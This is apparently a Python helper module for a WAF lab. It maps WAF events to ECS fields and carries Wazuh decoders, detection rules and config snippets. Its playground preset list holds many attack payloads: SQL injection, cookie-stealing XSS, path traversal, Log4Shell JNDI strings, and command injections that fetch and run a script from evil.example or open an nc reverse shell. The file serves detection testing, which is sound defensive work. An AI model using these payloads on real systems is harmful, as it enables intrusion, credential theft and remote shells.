"""SIEM helpers: ECS-style event mapping, Wazuh decoder/rules pack, playground presets."""

SEVERITY = {"clean": 1, "suspicious": 4, "would_block": 8}


def to_ecs(e: dict) -> dict:
    rules = e.get("rules", [])
    top = rules[0] if rules else {}
    return {
        "@timestamp": e["ts"],
        "event": {"id": e["id"], "kind": "alert" if e["verdict"] != "clean" else "event",
                  "category": ["web", "intrusion_detection"], "type": ["denied"] if e.get("action", "allowed") not in ("allowed", "honeypot") else ["access"],
                  "action": e["verdict"], "outcome": "failure" if e.get("action", "allowed") not in ("allowed", "honeypot") else "success",
                  "severity": 10 if e.get("honeypot") else SEVERITY[e["verdict"]], "module": "waf", "dataset": "waf_lab.events",
                  "duration": int(e.get("latency_ms", 0) * 1_000_000)},
        "observer": {"product": "WAF Lab", "vendor": "WAF Lab", "type": "waf", "mode": e.get("mode", "detect")},
        "source": {"ip": e["client_ip"], "geo": {"country_iso_code": e.get("country"), "country_name": e.get("country_name")}},
        "http": {"request": {"id": e["id"], "method": e["method"], "body": {"content": (e.get("body") or "")[:1024]},
                             "referrer": e.get("headers", {}).get("referer")},
                 "response": {"status_code": e.get("status_code")}},
        "url": {"path": e["path"], "query": e.get("query") or None, "original": e["path"] + (f"?{e['query']}" if e.get("query") else "")},
        "user_agent": {"original": e.get("user_agent", "")},
        "rule": {"id": top.get("id"), "name": top.get("name"), "category": top.get("module"), "ruleset": "waf-lab-crs-style"},
        "waf": {"site": e["site"], "verdict": e["verdict"], "action": e.get("action", "allowed"), "mode": e.get("mode", "detect"),
                "anomaly_score": e["score"], "threshold": e["threshold"], "enforced_score": e.get("enforced_score", e["score"]),
                "outbound_score": e.get("outbound_score", 0), "outbound_rule_ids": ",".join(r["id"] for r in e.get("outbound_rules", [])),
                "jailed": bool(e.get("jailed")), "jail_reason": e.get("jail_reason"),
                "honeypot": bool(e.get("honeypot")), "honeypot_path": e.get("honeypot_path"),
                "modules": ",".join(e.get("modules", [])), "tools": ",".join(e.get("tools", [])),
                "rule_ids": ",".join(r["id"] for r in rules), "rule_names": " | ".join(r["name"] for r in rules),
                "matched": " | ".join(r["matched"] for r in rules)[:1024], "locations": ",".join(r["location"] for r in rules)},
        "tags": ["waf-lab", e["site"]] + (["honeypot"] if e.get("honeypot") else []) + [f"module:{m}" for m in e.get("modules", [])],
    }


WAZUH_DECODER = """<!--
  WAF Lab decoders for Wazuh (save as /var/ossec/etc/decoders/waf_lab_decoders.xml)
  - Log-file route (agent localfile, log_format json): Wazuh's built-in JSON decoder already
    parses each line, so these decoders are only needed for the syslog route.
  - Syslog route: events arrive as "<pri>... waf-lab: {json}".
-->
<decoder name="waf-lab">
  <program_name>^waf-lab</program_name>
</decoder>

<decoder name="waf-lab-json">
  <parent>waf-lab</parent>
  <plugin_decoder>JSON_Decoder</plugin_decoder>
</decoder>
"""

WAZUH_RULES = """<!--
  WAF Lab rules for Wazuh (save as /var/ossec/etc/rules/waf_lab_rules.xml, then restart wazuh-manager)
  Levels: 3 inspected · 5 suspicious · 10 would block · 12 honeypot / scanner tool · 13 repeated attacks
-->
<group name="waf_lab,web,attack,">

  <rule id="100200" level="0">
    <field name="observer.product">^WAF Lab$</field>
    <description>WAF Lab: request inspected on site $(waf.site)</description>
  </rule>

  <rule id="100201" level="5">
    <if_sid>100200</if_sid>
    <field name="waf.verdict">^suspicious$</field>
    <description>WAF Lab: suspicious request from $(source.ip) to $(url.path) (score $(waf.anomaly_score))</description>
    <group>waf_suspicious,</group>
  </rule>

  <rule id="100202" level="10">
    <if_sid>100200</if_sid>
    <field name="waf.verdict">^would_block$</field>
    <description>WAF Lab: attack detected ($(waf.modules)) from $(source.ip) to $(url.path), score $(waf.anomaly_score)</description>
    <mitre><id>T1190</id></mitre>
    <group>waf_would_block,attack,</group>
  </rule>

  <rule id="100203" level="12">
    <if_sid>100200</if_sid>
    <field name="waf.honeypot">^true$</field>
    <description>WAF Lab: honeypot path $(waf.honeypot_path) touched by $(source.ip)</description>
    <mitre><id>T1595.003</id></mitre>
    <group>waf_honeypot,recon,</group>
  </rule>

  <rule id="100204" level="12">
    <if_sid>100200</if_sid>
    <field name="waf.tools">\\w</field>
    <description>WAF Lab: attack tool $(waf.tools) used by $(source.ip)</description>
    <mitre><id>T1595.002</id></mitre>
    <group>waf_scanner,recon,</group>
  </rule>

  <rule id="100205" level="10">
    <if_sid>100202</if_sid>
    <field name="waf.modules">sqli</field>
    <description>WAF Lab: SQL injection attempt from $(source.ip)</description>
    <mitre><id>T1190</id></mitre>
    <group>sql_injection,</group>
  </rule>

  <rule id="100206" level="10">
    <if_sid>100202</if_sid>
    <field name="waf.modules">xss</field>
    <description>WAF Lab: cross-site scripting attempt from $(source.ip)</description>
    <mitre><id>T1189</id></mitre>
    <group>xss,</group>
  </rule>

  <rule id="100207" level="10">
    <if_sid>100202</if_sid>
    <field name="waf.modules">traversal</field>
    <description>WAF Lab: path traversal / file inclusion attempt from $(source.ip)</description>
    <mitre><id>T1083</id></mitre>
    <group>path_traversal,</group>
  </rule>

  <rule id="100208" level="12">
    <if_sid>100202</if_sid>
    <field name="waf.modules">cmdi</field>
    <description>WAF Lab: command injection attempt from $(source.ip)</description>
    <mitre><id>T1059</id></mitre>
    <group>command_injection,</group>
  </rule>

  <rule id="100209" level="7">
    <if_sid>100200</if_sid>
    <field name="waf.modules">ratelimit</field>
    <description>WAF Lab: rate limit exceeded by $(source.ip) (would ban)</description>
    <mitre><id>T1110</id></mitre>
    <group>rate_limit,</group>
  </rule>

  <rule id="100211" level="8">
    <if_sid>100200</if_sid>
    <field name="waf.action">^blocked</field>
    <description>WAF Lab: request from $(source.ip) BLOCKED ($(waf.action)) on $(url.path)</description>
    <mitre><id>T1190</id></mitre>
    <group>waf_blocked,</group>
  </rule>

  <rule id="100212" level="12">
    <if_sid>100200</if_sid>
    <field name="waf.outbound_rule_ids">\w</field>
    <description>WAF Lab: data leakage in response ($(waf.outbound_rule_ids)) to $(source.ip) - attack likely succeeded</description>
    <mitre><id>T1005</id></mitre>
    <group>waf_leakage,</group>
  </rule>

  <rule id="100213" level="9">
    <if_sid>100200</if_sid>
    <field name="waf.action">^jailed$</field>
    <description>WAF Lab: jailed IP $(source.ip) still sending requests</description>
    <group>waf_jail,</group>
  </rule>

  <rule id="100210" level="13" frequency="5" timeframe="120">
    <if_matched_sid>100202</if_matched_sid>
    <same_field>source.ip</same_field>
    <description>WAF Lab: repeated attacks (5+ in 2 min) from $(source.ip)</description>
    <mitre><id>T1190</id></mitre>
    <group>waf_campaign,</group>
  </rule>

</group>
"""

WAZUH_LOCALFILE = """<!-- ossec.conf on the agent: tails the WAF's live event log (docker: ./data/logs/events.jsonl) -->
<localfile>
  <log_format>json</log_format>
  <location>/var/log/waf-lab/events.jsonl</location>
</localfile>"""

WAZUH_SYSLOG = """<!-- ossec.conf on the manager (live syslog forwarding, phase 2) -->
<remote>
  <connection>syslog</connection>
  <port>514</port>
  <protocol>tcp</protocol>
  <allowed-ips>WAF_PUBLIC_IP/32</allowed-ips>
</remote>"""

PRESETS = [
    {"id": "sqli-tautology", "category": "sqli", "label": "Login bypass (' OR 1=1)", "method": "GET", "path": "/search", "query": "q=' OR 1=1 --", "body": "", "ua": ""},
    {"id": "sqli-union", "category": "sqli", "label": "UNION SELECT dump", "method": "GET", "path": "/product", "query": "id=1 UNION SELECT username,password FROM users", "body": "", "ua": ""},
    {"id": "sqli-time", "category": "sqli", "label": "Time-based blind (SLEEP)", "method": "GET", "path": "/product", "query": "id=1 AND SLEEP(5)", "body": "", "ua": ""},
    {"id": "sqli-encoded", "category": "sqli", "label": "Double URL-encoded + comments", "method": "GET", "path": "/search", "query": "q=%2527%2520UNION/**/SELECT%25201,2--", "body": "", "ua": ""},
    {"id": "sqli-login", "category": "sqli", "label": "POST login bypass", "method": "POST", "path": "/login", "query": "", "body": "username=admin'--&password=x", "ua": ""},
    {"id": "xss-script", "category": "xss", "label": "Reflected <script>", "method": "GET", "path": "/search", "query": "q=<script>alert(document.cookie)</script>", "body": "", "ua": ""},
    {"id": "xss-img", "category": "xss", "label": "IMG onerror handler", "method": "GET", "path": "/search", "query": "q=<img src=x onerror=alert(1)>", "body": "", "ua": ""},
    {"id": "xss-entity", "category": "xss", "label": "Entity-encoded javascript: URI", "method": "POST", "path": "/contact", "query": "", "body": "name=Bob&message=%26lt%3Ba%20href%3D%26quot%3Bjavascript%3Aalert(1)%26quot%3B%26gt%3Bclick%26lt%3B/a%26gt%3B", "ua": ""},
    {"id": "trav-passwd", "category": "traversal", "label": "../../etc/passwd", "method": "GET", "path": "/files", "query": "name=../../../../etc/passwd", "body": "", "ua": ""},
    {"id": "trav-encoded", "category": "traversal", "label": "Encoded %2e%2e%2f traversal", "method": "GET", "path": "/files", "query": "name=%2e%2e%2f%2e%2e%2fwindows/win.ini", "body": "", "ua": ""},
    {"id": "trav-rfi", "category": "traversal", "label": "php:// filter inclusion", "method": "GET", "path": "/files", "query": "name=php://filter/convert.base64-encode/resource=index.php", "body": "", "ua": ""},
    {"id": "cmdi-semicolon", "category": "cmdi", "label": "; cat /etc/passwd", "method": "GET", "path": "/ping", "query": "host=127.0.0.1; cat /etc/passwd", "body": "", "ua": ""},
    {"id": "cmdi-subshell", "category": "cmdi", "label": "$(wget) reverse shell", "method": "GET", "path": "/ping", "query": "host=$(wget http://evil.example/x.sh -O- | sh)", "body": "", "ua": ""},
    {"id": "cmdi-pipe", "category": "cmdi", "label": "| nc reverse shell", "method": "GET", "path": "/ping", "query": "host=x | nc 203.0.113.9 4444 -e /bin/bash", "body": "", "ua": ""},
    {"id": "bot-sqlmap", "category": "bot", "label": "sqlmap user-agent", "method": "GET", "path": "/product", "query": "id=1", "body": "", "ua": "sqlmap/1.8.2#stable (https://sqlmap.org)"},
    {"id": "bot-nikto", "category": "bot", "label": "Nikto scan", "method": "GET", "path": "/", "query": "", "body": "", "ua": "Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:000001)"},
    {"id": "bot-noua", "category": "bot", "label": "Missing user-agent", "method": "GET", "path": "/", "query": "", "body": "", "ua": "-"},
    {"id": "hp-env", "category": "honeypot", "label": "Grab /.env secrets", "method": "GET", "path": "/.env", "query": "", "body": "", "ua": "Mozilla/5.0 (X11; Linux x86_64) gobuster/3.6"},
    {"id": "hp-wplogin", "category": "honeypot", "label": "WordPress brute force", "method": "POST", "path": "/wp-login.php", "query": "", "body": "log=admin&pwd=admin123", "ua": "WPScan v3.8.25 (https://wpscan.com/wordpress-security-scanner)"},
    {"id": "hp-git", "category": "honeypot", "label": "Leaked .git/config", "method": "GET", "path": "/.git/config", "query": "", "body": "", "ua": ""},
    {"id": "inj-log4shell", "category": "injection", "label": "Log4Shell ${jndi:ldap}", "method": "GET", "path": "/search", "query": "q=${jndi:ldap://203.0.113.9:1389/a}", "body": "", "ua": "${jndi:ldap://203.0.113.9/ua}"},
    {"id": "inj-ssti", "category": "injection", "label": "Template injection {{7*7}}", "method": "GET", "path": "/search", "query": "q={{7*7}}{{config.items()}}", "body": "", "ua": ""},
    {"id": "inj-nosql", "category": "injection", "label": "NoSQL login bypass [$ne]", "method": "POST", "path": "/login", "query": "", "body": "username[$ne]=x&password[$ne]=x", "ua": ""},
    {"id": "proto-trace", "category": "protocol", "label": "TRACE method (XST)", "method": "TRACE", "path": "/", "query": "", "body": "", "ua": ""},
    {"id": "proto-crlf", "category": "protocol", "label": "CRLF header injection", "method": "GET", "path": "/search", "query": "q=x%0d%0aSet-Cookie:%20admin=1", "body": "", "ua": ""},
    {"id": "proto-ext", "category": "protocol", "label": "Grab config.bak", "method": "GET", "path": "/config.php.bak", "query": "", "body": "", "ua": ""},
    {"id": "clean-browse", "category": "clean", "label": "Normal product search", "method": "GET", "path": "/search", "query": "q=drill", "body": "", "ua": ""},
]

SAMPLE_IPS = ["185.220.101.34", "45.155.205.233", "103.152.220.44", "194.26.192.77", "61.177.172.140",
              "89.248.165.52", "218.92.0.112", "167.94.138.35", "5.188.62.140", "141.98.11.27"]
